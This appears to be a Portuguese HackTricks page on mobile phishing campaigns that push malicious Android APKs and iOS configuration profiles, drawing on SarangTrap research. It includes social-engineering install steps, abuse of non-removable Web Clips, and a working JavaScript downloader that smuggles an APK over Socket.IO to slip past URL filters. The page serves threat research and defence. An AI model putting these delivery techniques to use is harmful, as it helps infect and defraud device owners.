# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing móvel e distribuição de aplicativos maliciosos (Android e iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Esta página aborda técnicas usadas por agentes de ameaças para distribuir **APKs maliciosos para Android** e **perfis de configuração móvel para iOS** por meio de phishing (SEO, engenharia social, lojas falsas, aplicativos de namoro, etc.).
> O material foi adaptado da campanha SarangTrap, exposta pela Zimperium zLabs (2025), e de outras pesquisas públicas.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Fluxo de ataque

1. **Infraestrutura de SEO/phishing**
   * Registrar dezenas de domínios semelhantes (namoro, compartilhamento na nuvem, serviços automotivos…).  
     – Usar palavras-chave e emojis no idioma local no elemento `<title>` para obter uma boa classificação no Google.  
     – Hospedar instruções de instalação para Android (*ambos* , `.apk`) e iOS na mesma página de destino.
2. **Download do primeiro estágio**
   * Android: link direto para um APK *não assinado* ou de uma “loja de terceiros”.  
   * iOS: `itms-services://` ou link HTTPS direto para um perfil **mobileconfig** malicioso (veja abaixo).
3. **Comportamento pós-instalação no Android**
   * Execução condicionada por C2, abuso de permissões, técnicas para contornar proteções de instaladores intermediários, coleta em segundo plano e outros comportamentos de malware após a instalação são abordados na página dedicada à pós-exploração de malware para Android, abaixo.
4. **Técnica de entrega para iOS**
   * Um único **perfil de configuração móvel** pode solicitar `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` etc. para inscrever o dispositivo em um gerenciamento semelhante ao “MDM”.  
   * Instruções de engenharia social:
     1. Abrir Ajustes ➜ *Perfil baixado*.
     2. Tocar em *Instalar* três vezes (capturas de tela na página de phishing).  
     3. Confiar no perfil não assinado ➜ o invasor obtém permissões para acessar *Contatos* e *Fotos* sem análise da App Store.
5. **Payload de Web Clip no iOS (ícone de aplicativo de phishing)**
   * Os payloads `com.apple.webClip.managed` podem **fixar um URL de phishing na Tela de Início** com um ícone/rótulo personalizado.
   * Os Web Clips podem ser executados em **tela cheia** (ocultando a interface do navegador) e marcados como **não removíveis**, obrigando a vítima a apagar o perfil para remover o ícone.<sup>[[3]](#references)</sup>
6. **Camada de rede**
   * HTTP sem criptografia, geralmente na porta 80, com um cabeçalho HOST como `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (sem TLS → fácil de detectar).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Pós-exploração de malware para Android

Para conhecer práticas de malware Android após a instalação, como C2, abuso dos Serviços de Acessibilidade, sobreposições, automação ATS, carregamento de DEX em etapas, SMS premium e persistência, consulte:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>APK Smuggling baseado em Socket.IO/WebSocket + páginas falsas da Google Play

Cada vez mais, os atacantes substituem links estáticos para APKs por um canal Socket.IO/WebSocket incorporado em iscas que imitam a Google Play. Isso oculta o URL do payload, contorna filtros de URL/extensão e mantém uma experiência de instalação realista.<sup>[[2]](#references)[[4]](#references)</sup>

Fluxo típico do cliente observado em campanhas reais:

<details>
<summary>Downloader falso da Play com Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Por que isso burla controles simples:
- Nenhum URL estático de APK é exposto; o payload é reconstruído na memória a partir de quadros WebSocket.
- Filtros de URL/MIME/extensão que bloqueiam respostas .apk diretas podem não detectar dados binários transportados por WebSockets/Socket.IO.
- Rastreadores e ambientes isolados de análise de URL que não executam WebSockets não recuperarão o payload.

Veja também práticas e ferramentas para WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [A face sombria do romance: campanha de extorsão SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Configurações de payload de Web Clips para dispositivos Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Cavalo de Troia bancário que tem como alvo usuários de Android na Indonésia e no Vietnã](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
